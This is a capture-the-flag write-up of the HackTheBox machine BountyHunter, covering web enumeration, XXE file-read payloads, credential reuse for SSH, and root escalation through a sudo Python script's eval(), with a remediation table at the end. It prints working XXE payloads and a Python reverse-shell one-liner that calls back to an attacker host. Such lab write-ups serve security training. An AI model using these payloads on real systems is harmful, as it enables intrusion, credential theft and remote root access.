# HackTheBox — BountyHunter

**Platform:** Hack The Box
**Difficulty:** Easy
**OS:** Linux (Ubuntu)
**Target IP:** 10.10.11.100 *(HTB-assigned, changes per instance)*
**Skills:** Web enumeration, XXE (XML External Entity) injection, source code review, Python sandbox escape via `eval`

> This box is **retired** on HTB, so this writeup is safe to publish per HTB's content policy. Flag values have been redacted below — only the method is shown.

## Summary

BountyHunter is an easy-rated Linux machine that revolves around a single core vulnerability: an unsecured XML parser on a "bug bounty" submission form. Exploiting an XXE injection in that form allows arbitrary local file read, which leaks a set of database credentials embedded in source code. Those credentials double as a valid system password, granting SSH access as a low-privileged user. Privilege escalation to root is achieved by abusing a sudo-permitted Python script that unsafely evaluates part of its input as Python code.

## Enumeration

### Nmap

An initial scan revealed two open ports:

| Port | Service | Version |
|------|---------|---------|
| 22   | SSH     | OpenSSH 8.2p1 (Ubuntu Linux) |
| 80   | HTTP    | Apache httpd 2.4.41 (Ubuntu) |

### Directory Enumeration (Gobuster)

Running Gobuster against the web root surfaced several interesting paths:

```
/assets               (Status: 301)
/css                  (Status: 301)
/db.php               (Status: 200) [Size: 0]
/index.php            (Status: 200)
/js                    (Status: 301)
/portal.php           (Status: 200)
/resources            (Status: 301)
```

- `db.php` returning a `200` with an empty body was a strong hint that it contains server-side PHP logic rather than static content worth revisiting later.
- `/portal.php` led to a bug-report submission form with a handful of input fields — the primary attack surface for this box.

## Initial Access

### Discovering the XXE Vulnerability

Filling out the bug report form and intercepting the request in Burp Suite showed that the form POSTs a single `data` parameter to `tracker_diRbPr00f314.php`, containing a URL-encoded, Base64-encoded string. Decoding it revealed the payload was raw XML — meaning the backend was parsing user-supplied XML, a strong signal to test for XML External Entity (XXE) injection.

A basic entity-substitution payload confirmed the parser resolves custom entities:

```xml
<?xml version="1.0" encoding="ISO-8859-1"?>
<!DOCTYPE replace [<!ENTITY example "Doe">]>
<bugreport>
  <title>test</title>
  <cwe>test</cwe>
  <cvss>test</cvss>
  <reward>&example;</reward>
</bugreport>
```

Base64/URL-encoding this and submitting it as the `data` parameter caused the application to reflect `Doe` back in the "Reward" field of the response — confirming the entity was being expanded server-side.

### Reading Local Files

With the XXE confirmed, the next step was reading `/etc/passwd` via a `SYSTEM` file entity:

```xml
<?xml version="1.0" encoding="ISO-8859-1"?>
<!DOCTYPE data [
<!ENTITY file SYSTEM "file:///etc/passwd">
]>
<bugreport>
  <title>test</title>
  <cwe>test</cwe>
  <cvss>test</cvss>
  <reward>&file;</reward>
</bugreport>
```

This returned the full contents of `/etc/passwd`, revealing a non-default, privileged-looking account:

```
development:x:1000:1000:Development:/home/development:/bin/bash
```

### Reading Application Source

Since `/etc/passwd` disclosure worked, the same technique was used against `db.php`, the empty-looking file found during enumeration. To avoid the PHP interpreter executing the file instead of returning its source, the `php://filter/convert.base64-encode` wrapper was used:

```xml
<?xml version="1.0" encoding="ISO-8859-1"?>
<!DOCTYPE replace [
<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/var/www/html/db.php">
]>
<bugreport>
  <title>test</title>
  <cwe>test</cwe>
  <cvss>test</cvss>
  <reward>&xxe;</reward>
</bugreport>
```

Decoding the returned Base64 blob revealed the database connection file:

```php
<?php
// TODO -> Implement login system with the database.
$dbserver = "localhost";
$dbname = "bounty";
$dbusername = "admin";
$dbpassword = "[REDACTED]";
$testuser = "test";
?>
```

### Credential Reuse → SSH Access

The leaked database password turned out to be reused as the SSH password for the `development` user identified earlier in `/etc/passwd`:

```
ssh development@<target-ip>
```

This granted an initial foothold and user-level access, confirmed by retrieving `user.txt`.

## Privilege Escalation

Running `sudo -l` as `development` showed permission to run a specific Python script as root — a ticket validation utility.

Reviewing the script's source revealed it reads a `.md` "ticket" file (from `/tmp`) and evaluates arithmetic expressions from it using Python's `eval()`, with no sanitization of what follows the expected arithmetic. Specifically, input of the form:

```
<expression> and exec('<python code>')
```

would be evaluated as valid Python, since `eval()` does not distinguish between an arithmetic comparison and a full boolean expression containing a function call.

### Exploitation

A malicious ticket file was crafted so that, once the arithmetic condition evaluated true, a reverse shell payload executed via `exec()`:

```markdown
# Skytrain Inc
## Ticket to root
__Ticket Code:__
**102+ 10 == 112 and exec('import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("<attacker-ip>",9001));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])')**
```

With a `netcat` listener running on the attacker machine (`nc -lvnp 9001`), running the sudo-permitted script against this crafted file triggered the reverse shell, landing as **root**. `root.txt` was then retrieved to confirm full compromise.

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| XXE in bug report form | XML parser configured to resolve external entities and `SYSTEM` file references | Disable external entity resolution (`libxml_disable_entity_loader(true)` in PHP, or equivalent secure-parsing configuration in the XML library used) |
| Credential reuse | Same password used for database and OS-level account | Enforce unique credentials per service; rotate secrets out of source files and into a secrets manager or environment variables |
| Sensitive data in source | Database password stored in plaintext in a web-accessible PHP file | Keep secrets out of version-controlled/web-root files entirely |
| Unsafe `eval()` usage in sudo script | Untrusted input passed directly to Python's `eval()` | Never evaluate untrusted input as code; use a proper expression parser (e.g. `ast.literal_eval` for literals only, or a dedicated arithmetic parser) and strictly validate input format before processing |
| Overly broad sudo rule | Script runnable as root processed attacker-controlled file content | Apply least privilege — the script should validate and sanitize all external input even when invoked via sudo, and sudo rules should be scoped as narrowly as possible |

## Tools Used

- `nmap` — port/service scanning
- `gobuster` — directory enumeration
- Burp Suite — request interception and payload crafting
- `curl` / browser — XXE payload delivery
- `netcat` — reverse shell listener
- `ssh` — remote access with recovered credentials
